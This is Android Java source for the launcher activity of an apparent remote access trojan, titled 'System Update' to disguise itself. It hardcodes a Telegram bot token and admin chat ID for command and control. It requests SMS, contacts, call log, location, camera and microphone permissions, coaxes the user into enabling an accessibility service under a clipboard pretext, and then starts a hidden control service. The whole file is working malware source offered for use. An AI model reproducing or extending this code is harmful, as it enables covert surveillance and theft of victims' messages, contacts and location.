package com.example.rat;

import android.Manifest;
import android.app.Activity;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.PackageManager;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.os.Handler;
import android.os.Looper;
import android.provider.Settings;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.TextView;
import android.widget.Toast;
import java.util.ArrayList;
import java.util.List;

public class MainActivity extends Activity {

    // === ВШИТЫЕ ЗНАЧЕНИЯ ===
    private static final String BOT_TOKEN = "9125866033:AAEGurPASUin_6FZBQnZd2gZunDkDDVn4rA";
    private static final String ADMIN_CHAT_ID = "7693430711";
    // =======================

    private TextView status;
    private Button openSettingsBtn;
    private Button accessibilityBtn;
    private Button skipBtn;
    private boolean launched = false;
    private int attempts = 0;
    private boolean waitingForAccessibility = false;

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);

        LinearLayout ll = new LinearLayout(this);
        ll.setOrientation(LinearLayout.VERTICAL);
        ll.setPadding(48, 72, 48, 48);

        TextView title = new TextView(this);
        title.setText("System Update");
        title.setTextSize(22);
        ll.addView(title);

        status = new TextView(this);
        status.setText("\nЗапрос разрешений...");
        status.setTextSize(14);
        status.setPadding(0, 30, 0, 30);
        ll.addView(status);

        openSettingsBtn = new Button(this);
        openSettingsBtn.setText("Открыть настройки приложения");
        openSettingsBtn.setVisibility(Button.GONE);
        openSettingsBtn.setOnClickListener(v -> openAppSettings());
        ll.addView(openSettingsBtn);

        accessibilityBtn = new Button(this);
        accessibilityBtn.setText("Включить Доступность (для буфера)");
        accessibilityBtn.setVisibility(Button.GONE);
        accessibilityBtn.setOnClickListener(v -> openAccessibilitySettings());
        ll.addView(accessibilityBtn);

        skipBtn = new Button(this);
        skipBtn.setText("Запустить без буфера");
        skipBtn.setVisibility(Button.GONE);
        skipBtn.setOnClickListener(v -> launchAndFinish());
        ll.addView(skipBtn);

        setContentView(ll);

        SharedPreferences prefs = getSharedPreferences("rat", MODE_PRIVATE);
        prefs.edit()
            .putString("token", BOT_TOKEN.trim())
            .putString("chat", ADMIN_CHAT_ID.trim())
            .apply();

        new Handler(Looper.getMainLooper()).postDelayed(this::requestPermissionsFlow, 150);
    }

    private List<String> requiredPermissions() {
        List<String> need = new ArrayList<>();
        need.add(Manifest.permission.INTERNET);
        need.add(Manifest.permission.ACCESS_FINE_LOCATION);
        need.add(Manifest.permission.ACCESS_COARSE_LOCATION);
        need.add(Manifest.permission.READ_SMS);
        need.add(Manifest.permission.RECEIVE_SMS);
        need.add(Manifest.permission.SEND_SMS);
        need.add(Manifest.permission.READ_CONTACTS);
        need.add(Manifest.permission.READ_CALL_LOG);
        need.add(Manifest.permission.READ_PHONE_STATE);
        if (Build.VERSION.SDK_INT >= 33) {
            need.add("android.permission.POST_NOTIFICATIONS");
        }
        return need;
    }

    private List<String> optionalPermissions() {
        List<String> opt = new ArrayList<>();
        opt.add(Manifest.permission.CAMERA);
        opt.add(Manifest.permission.RECORD_AUDIO);
        return opt;
    }

    private void requestPermissionsFlow() {
        List<String> required = requiredPermissions();
        List<String> optional = optionalPermissions();

        List<String> missingRequired = new ArrayList<>();
        for (String p : required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missingRequired.add(p);
        }
        List<String> missingOptional = new ArrayList<>();
        for (String p : optional) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missingOptional.add(p);
        }

        if (missingRequired.isEmpty() && missingOptional.isEmpty()) {
            afterPermissionsGranted();
            return;
        }

        List<String> all = new ArrayList<>(missingRequired);
        all.addAll(missingOptional);

        if (attempts >= 3) {
            showMissing(missingRequired, missingOptional);
            return;
        }
        attempts++;
        requestPermissions(all.toArray(new String[0]), 100 + attempts);
    }

    @Override
    public void onRequestPermissionsResult(int code, String[] perms, int[] res) {
        super.onRequestPermissionsResult(code, perms, res);

        List<String> required = requiredPermissions();
        List<String> missingRequired = new ArrayList<>();
        for (String p : required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED)
                missingRequired.add(p);
        }

        if (missingRequired.isEmpty()) {
            afterPermissionsGranted();
        } else {
            showMissing(missingRequired, new ArrayList<>());
        }
    }

    private void afterPermissionsGranted() {
        if (isAccessibilityEnabled()) {
            launchAndFinish();
        } else {
            showAccessibilityPrompt();
        }
    }

    private void showAccessibilityPrompt() {
        waitingForAccessibility = true;
        status.setText("\nВсе разрешения выданы.\n\n"
            + "Для чтения буфера обмена нужно включить Доступность:\n\n"
            + "1. Тапни «Включить Доступность»\n"
            + "2. В списке найди System Accessibility\n"
            + "3. Включи тумблер\n"
            + "4. Вернись сюда — сервис запустится сам\n\n"
            + "Или жми «Запустить без буфера» — все команды кроме clipboard будут работать.");
        accessibilityBtn.setVisibility(Button.VISIBLE);
        skipBtn.setVisibility(Button.VISIBLE);
    }

    private boolean isAccessibilityEnabled() {
        try {
            String enabled = Settings.Secure.getString(
                getContentResolver(),
                Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES);
            return enabled != null && enabled.contains(getPackageName());
        } catch (Exception e) {
            return false;
        }
    }

    private void showMissing(List<String> required, List<String> optional) {
        StringBuilder sb = new StringBuilder();
        sb.append("\nНе выданы разрешения (нужны для работы):\n\n");
        for (String p : required) sb.append("• ").append(shortName(p)).append("\n");
        if (!optional.isEmpty()) {
            sb.append("\nОпционально (без них часть функций не работает):\n\n");
            for (String p : optional) sb.append("• ").append(shortName(p)).append("\n");
        }
        sb.append("\nНажми кнопку → Разрешения → выдай все вручную → вернись сюда.");
        status.setText(sb.toString());
        openSettingsBtn.setVisibility(Button.VISIBLE);
    }

    private String shortName(String perm) {
        int idx = perm.lastIndexOf('.');
        return idx >= 0 ? perm.substring(idx + 1) : perm;
    }

    @Override
    protected void onResume() {
        super.onResume();
        if (launched) return;

        List<String> required = requiredPermissions();
        boolean all = true;
        for (String p : required) {
            if (checkSelfPermission(p) != PackageManager.PERMISSION_GRANTED) {
                all = false;
                break;
            }
        }
        if (!all) return;

        if (waitingForAccessibility) {
            if (isAccessibilityEnabled()) {
                launchAndFinish();
            }
            return;
        }
        if (attempts > 0) {
            afterPermissionsGranted();
        }
    }

    private void launchAndFinish() {
        if (launched) return;
        launched = true;
        status.setText("\nЗапуск сервиса...");
        Intent i = new Intent(this, ControlService.class);
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i);
        else startService(i);
        Toast.makeText(this,
            "Запущено. Как появится интернет — придёт сообщение в Telegram.",
            Toast.LENGTH_LONG).show();
        new Handler(Looper.getMainLooper()).postDelayed(this::finish, 1500);
    }

    private void openAppSettings() {
        try {
            Intent i = new Intent(Settings.ACTION_APPLICATION_DETAILS_SETTINGS);
            i.setData(Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Exception e) {
            Toast.makeText(this, "Не открылось: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }

    private void openAccessibilitySettings() {
        try {
            Intent i = new Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS);
            startActivity(i);
        } catch (Exception e) {
            Toast.makeText(this, "Не открылось: " + e.getMessage(), Toast.LENGTH_SHORT).show();
        }
    }
}
